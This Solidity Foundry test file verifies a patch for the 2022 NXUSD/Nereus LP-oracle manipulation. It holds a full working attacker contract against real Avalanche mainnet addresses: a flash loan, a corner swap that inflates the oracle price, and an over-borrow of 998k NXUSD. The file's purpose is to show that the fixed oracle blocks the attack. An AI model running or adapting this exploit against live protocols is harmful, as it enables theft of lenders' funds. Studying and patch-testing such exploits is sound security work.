// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the NXUSD / Nereus (Sep 2022) LP-oracle manipulation.
//
// The fix (patch/fix.diff): JLPWAVAXUSDCOracle._get() prices the USDC/WAVAX JLP token with
// the fair-LP formula 2*sqrt(reserveWAVAX*reserveUSDC*pAVAX*pUSDC)/totalSupply instead of the
// reserve sum (reserveWAVAX*pAVAX + reserveUSDC*pUSDC)/totalSupply. A swap keeps the reserve
// product k, so the flash-loan "corner swap" no longer inflates the LP price.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground runs
// in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-09-NXUSD_exp --match-path test/NXUSD_patch.sol -vv

interface INXDegenBox {
    function setMasterContractApproval(
        address user,
        address masterContract,
        bool approved,
        uint8 v,
        bytes32 r,
        bytes32 s
    ) external;
    function balanceOf(address token, address user) external view returns (uint256);
    function toAmount(address token, uint256 share, bool roundUp) external view returns (uint256);
}

interface INXCauldron {
    function updateExchangeRate() external returns (bool, uint256);
    function exchangeRate() external view returns (uint256);
    function userBorrowPart(address user) external view returns (uint256);
    function userCollateralShare(address user) external view returns (uint256);
    function COLLATERIZATION_RATE() external view returns (uint256);
    function cook(
        uint8[] calldata actions,
        uint256[] calldata values,
        bytes[] calldata datas
    ) external payable returns (uint256, uint256);
}

interface INXOracle {
    function peek(bytes calldata data) external view returns (bool, uint256);
}

address constant ORACLE = 0xf955a6694C6F5629f5Ecd514094B3bd450b59000;
address constant AAVE_POOL = 0x794a61358D6845594F94dc1DB02A252b5b4814aD;
address constant ROUTER = 0x60aE616a2155Ee3d9A68541Ba4544862310933d4;
address constant PAIR = 0xf4003F4efBE8691B60249E6afbD307aBE7758adb;
address constant CRV_POOL1 = 0x001E3BA199B4FF4B5B6e97aCD96daFC0E2e4156e;
address constant CRV_POOL2 = 0x3a43A5851A3e3E0e25A3c1089670269786be1577;
address constant WAVAX_ADDR = 0xB31f66AA3C1e785363F0875A1B74E27b85FD66c7;
address constant USDC_E_ADDR = 0xA7D7079b0FEaD91F3e65f86E8915Cb59c1a4C664;
address constant USDC_ADDR = 0xB97EF9Ef8734C71904D8002F8b6Bc66Dd9c48a6E;
address constant NXUSD_ADDR = 0xF14f4CE569cB3679E99d5059909E23B07bd2F387;
address constant DEGENBOX = 0x0B1F9C2211F77Ec3Fa2719671c5646cf6e59B775;
address constant CAULDRON = 0xC0A7a7F141b6A5Bce3EC1B81823c8AFA456B6930;
address constant META_POOL = 0x6BF6fc7EaF84174bb7e1610Efd865f0eBD2AA96D;
address constant MASTER_CONTRACT = 0xE767C6C3Bf42f550A5A258A379713322B6c4c060;

/// The DeFiHackLabs attack from test/NXUSD_exp.sol, moved into its own contract so it can run
/// against both versions. Same flash loan, same swaps, same cook() batch, same amounts.
contract NXUSDAttacker {
    ILendingPool aaveLendingPool = ILendingPool(AAVE_POOL);
    Uni_Router_V2 Router = Uni_Router_V2(ROUTER);
    Uni_Pair_V2 Pair = Uni_Pair_V2(PAIR);
    ICurvePool CRVPool1 = ICurvePool(CRV_POOL1);
    ICurvePool CRVPool2 = ICurvePool(CRV_POOL2);
    IERC20 WAVAX = IERC20(WAVAX_ADDR);
    IERC20 USDC_e = IERC20(USDC_E_ADDR);
    IERC20 USDC = IERC20(USDC_ADDR);
    IERC20 NXUSD = IERC20(NXUSD_ADDR);
    INXDegenBox DegenBox = INXDegenBox(DEGENBOX);
    INXCauldron CauldronV2 = INXCauldron(CAULDRON);

    address[] public _assets = [USDC_ADDR];
    uint256[] public _amounts = [51_000_000_000_000];
    uint256[] public _modes = [0];
    uint8[] public actions = [5, 21, 20, 10];
    uint256[] public values = [0, 0, 0, 0];
    uint256 borrowAmounts = 998_000 * 1e18;
    uint256 share = 0;

    function run() external {
        USDC.approve(address(Router), type(uint256).max);
        WAVAX.approve(address(Router), type(uint256).max);
        aaveLendingPool.flashLoan(address(this), _assets, _amounts, _modes, address(this), new bytes(1), 0);
    }

    function executeOperation(
        address[] memory,
        uint256[] memory,
        uint256[] memory,
        address,
        bytes memory
    ) public returns (bool) {
        buyWAVAXAndAddLP();
        address[] memory path = new address[](2);
        path[0] = address(USDC);
        path[1] = address(WAVAX);
        Router.swapExactTokensForTokens(USDC.balanceOf(address(this)), 0, path, address(this), block.timestamp);

        NXUSD.approve(address(CRVPool1), type(uint256).max);
        Pair.approve(address(DegenBox), type(uint256).max);
        DegenBox.setMasterContractApproval(address(this), MASTER_CONTRACT, true, 0, 0, 0);
        CauldronV2.updateExchangeRate();
        bytes[] memory datas = new bytes[](4);
        datas[0] = abi.encode(borrowAmounts, address(this));
        datas[1] = abi.encode(NXUSD, address(this), borrowAmounts, share);
        datas[2] = abi.encode(Pair, address(this), 45_330_977_931_305_070, share);
        datas[3] = abi.encode(-2, address(this), false);
        CauldronV2.cook(actions, values, datas);

        sellWAVAX();
        CRVPool1.exchange_underlying(META_POOL, 0, 2, 998_000 * 1e18, 950_000 * 1e6);
        USDC_e.approve(address(CRVPool2), type(uint256).max);
        CRVPool2.exchange(0, 1, 800_000 * 1e6, 700_000 * 1e6);
        sellUSDC_e();
        USDC.approve(address(aaveLendingPool), type(uint256).max);
        return true;
    }

    function buyWAVAXAndAddLP() internal {
        address[] memory path = new address[](2);
        path[0] = address(USDC);
        path[1] = address(WAVAX);
        Router.swapExactTokensForTokens(280_000 * 1e6, 0, path, address(this), block.timestamp);
        Router.addLiquidity(
            address(USDC), address(WAVAX), 260_000 * 1e6, 500_000 * 1e18, 250_000 * 1e6, 0, address(this), block.timestamp
        );
    }

    function sellWAVAX() internal {
        address[] memory path = new address[](2);
        path[0] = address(WAVAX);
        path[1] = address(USDC);
        Router.swapExactTokensForTokens(WAVAX.balanceOf(address(this)), 0, path, address(this), block.timestamp + 60);
    }

    function sellUSDC_e() internal {
        address[] memory path = new address[](2);
        USDC_e.approve(address(Router), type(uint256).max);
        path[0] = address(USDC_e);
        path[1] = address(USDC);
        Router.swapExactTokensForTokens(USDC_e.balanceOf(address(this)), 0, path, address(this), block.timestamp + 60);
    }
}

contract NXUSDPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xf955a6694c6f5629f5ecd514094b3bd450b59000.hex";

    IERC20 constant USDC = IERC20(USDC_ADDR);
    IERC20 constant WAVAX = IERC20(WAVAX_ADDR);
    IERC20 constant NXUSD = IERC20(NXUSD_ADDR);
    INXDegenBox constant BOX = INXDegenBox(DEGENBOX);
    INXCauldron constant CAULDRON_V2 = INXCauldron(CAULDRON);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8551", 19_613_451);
        vm.label(ORACLE, "JLPWAVAXUSDCOracle");
        vm.label(CAULDRON, "CauldronV2");
        vm.label(DEGENBOX, "DegenBox");
    }

    function _applyPatch() internal {
        vm.etch(ORACLE, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// NXUSD the Cauldron can still lend out (its share balance in the DegenBox).
    function _cauldronNxusd() internal view returns (uint256) {
        return BOX.balanceOf(NXUSD_ADDR, CAULDRON);
    }

    function _rate() internal view returns (uint256 rate) {
        (, rate) = INXOracle(ORACLE).peek("");
    }

    /// USD (1e18) per whole LP token implied by an oracle rate (rate = LP wei per 1e18 USD).
    function _usdPerLp(uint256 rate) internal pure returns (uint256) {
        return 1e36 / rate;
    }

    /// Control: the unpatched oracle lets the attack borrow 998k NXUSD and keep ~371k USDC.
    function test_vulnerable_exploitDrainsCauldron() public {
        uint256 cauldronBefore = _cauldronNxusd();
        NXUSDAttacker attacker = new NXUSDAttacker();
        attacker.run();
        uint256 profit = USDC.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDC profit", profit, 6);
        emit log_named_decimal_uint("vulnerable: Cauldron NXUSD lent out", cauldronBefore - _cauldronNxusd(), 18);
        emit log_named_decimal_uint("vulnerable: attacker debt (borrow part)", CAULDRON_V2.userBorrowPart(address(attacker)), 18);
        assertGt(profit, 370_000 * 1e6, "vulnerable oracle should be exploitable");
        assertGe(cauldronBefore - _cauldronNxusd(), 998_000 * 1e18, "Cauldron lent out 998k NXUSD");
    }

    /// The patched oracle: the same attack is insolvent at cook() and the whole transaction reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 cauldronBefore = _cauldronNxusd();
        NXUSDAttacker attacker = new NXUSDAttacker();
        vm.expectRevert(bytes("Cauldron: user insolvent"));
        attacker.run();
        emit log_named_decimal_uint("patched: attacker USDC", USDC.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("patched: Cauldron NXUSD available", _cauldronNxusd(), 18);
        assertEq(USDC.balanceOf(address(attacker)), 0, "attacker keeps nothing");
        assertEq(_cauldronNxusd(), cauldronBefore, "Cauldron lends nothing");
        assertEq(CAULDRON_V2.userBorrowPart(address(attacker)), 0, "no debt opened");
    }

    /// The patched oracle gives the same price as the original one for the untouched pool, and a
    /// 50M USDC swap into the pool (the attack's corner swap) barely moves it.
    function test_patched_priceMatchesAndResistsSwap() public {
        uint256 originalRate = _rate();
        _applyPatch();
        uint256 patchedRate = _rate();
        emit log_named_decimal_uint("USD per LP, original oracle", _usdPerLp(originalRate), 18);
        emit log_named_decimal_uint("USD per LP, patched oracle", _usdPerLp(patchedRate), 18);
        // Balanced pool: both formulas agree to within 0.5%.
        assertApproxEqRel(patchedRate, originalRate, 0.005e18, "same fair price on an un-manipulated pool");

        address whale = makeAddr("whale");
        deal(USDC_ADDR, whale, 50_000_000 * 1e6);
        vm.startPrank(whale);
        USDC.approve(ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = USDC_ADDR;
        path[1] = WAVAX_ADDR;
        Uni_Router_V2(ROUTER).swapExactTokensForTokens(50_000_000 * 1e6, 0, path, whale, block.timestamp);
        vm.stopPrank();

        uint256 afterSwap = _rate();
        emit log_named_decimal_uint("USD per LP, patched oracle after 50M USDC swap", _usdPerLp(afterSwap), 18);
        // Only the 0.3% swap fee grows k; the fair price moves by well under 1%.
        assertApproxEqRel(afterSwap, patchedRate, 0.01e18, "swap does not move the fair LP price");
        // What the attacker's 0.0453 LP is worth at the fair price, and the market's max LTV.
        emit log_named_decimal_uint("attacker's 0.0453 LP at the fair price (USD)", 45_330_977_931_305_070 * 1e18 / afterSwap, 18);
        emit log_named_decimal_uint("COLLATERIZATION_RATE (1e5 = 100%)", CAULDRON_V2.COLLATERIZATION_RATE(), 3);
    }

    /// An honest user can still post JLP collateral and borrow NXUSD through cook() at the
    /// patched (fair) price, within the market's collateralization ratio.
    function test_patched_honestBorrowStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(USDC_ADDR, alice, 100_000 * 1e6);
        deal(WAVAX_ADDR, alice, 10_000 * 1e18);

        vm.startPrank(alice);
        USDC.approve(ROUTER, type(uint256).max);
        WAVAX.approve(ROUTER, type(uint256).max);
        (,, uint256 lp) = Uni_Router_V2(ROUTER).addLiquidity(
            USDC_ADDR, WAVAX_ADDR, 100_000 * 1e6, 10_000 * 1e18, 0, 0, alice, block.timestamp
        );
        CAULDRON_V2.updateExchangeRate();
        uint256 rate = CAULDRON_V2.exchangeRate();
        uint256 collateralUsd = lp * 1e18 / rate;
        uint256 borrow = collateralUsd / 2; // 50% LTV
        emit log_named_decimal_uint("alice LP", lp, 18);
        emit log_named_decimal_uint("alice collateral value (USD)", collateralUsd, 18);

        IERC20(PAIR).approve(DEGENBOX, type(uint256).max);
        BOX.setMasterContractApproval(alice, MASTER_CONTRACT, true, 0, 0, 0);
        uint8[] memory actions = new uint8[](4);
        actions[0] = 5;
        actions[1] = 21;
        actions[2] = 20;
        actions[3] = 10;
        uint256[] memory values = new uint256[](4);
        bytes[] memory datas = new bytes[](4);
        datas[0] = abi.encode(borrow, alice);
        datas[1] = abi.encode(NXUSD_ADDR, alice, borrow, uint256(0));
        datas[2] = abi.encode(PAIR, alice, lp, uint256(0));
        datas[3] = abi.encode(int256(-2), alice, false);
        CAULDRON_V2.cook(actions, values, datas);
        vm.stopPrank();

        emit log_named_decimal_uint("alice NXUSD borrowed", NXUSD.balanceOf(alice), 18);
        assertEq(NXUSD.balanceOf(alice), borrow, "alice receives the NXUSD she borrowed");
        assertGt(CAULDRON_V2.userCollateralShare(alice), 0, "collateral posted");

        // Borrowing far past the fair collateral value is still refused.
        address bob = makeAddr("bob");
        deal(USDC_ADDR, bob, 100_000 * 1e6);
        deal(WAVAX_ADDR, bob, 10_000 * 1e18);
        vm.startPrank(bob);
        USDC.approve(ROUTER, type(uint256).max);
        WAVAX.approve(ROUTER, type(uint256).max);
        (,, uint256 bobLp) = Uni_Router_V2(ROUTER).addLiquidity(
            USDC_ADDR, WAVAX_ADDR, 100_000 * 1e6, 10_000 * 1e18, 0, 0, bob, block.timestamp
        );
        IERC20(PAIR).approve(DEGENBOX, type(uint256).max);
        BOX.setMasterContractApproval(bob, MASTER_CONTRACT, true, 0, 0, 0);
        datas[0] = abi.encode(collateralUsd * 2, bob);
        datas[1] = abi.encode(NXUSD_ADDR, bob, collateralUsd * 2, uint256(0));
        datas[2] = abi.encode(PAIR, bob, bobLp, uint256(0));
        datas[3] = abi.encode(int256(-2), bob, false);
        vm.expectRevert(bytes("Cauldron: user insolvent"));
        CAULDRON_V2.cook(actions, values, datas);
        vm.stopPrank();
    }
}
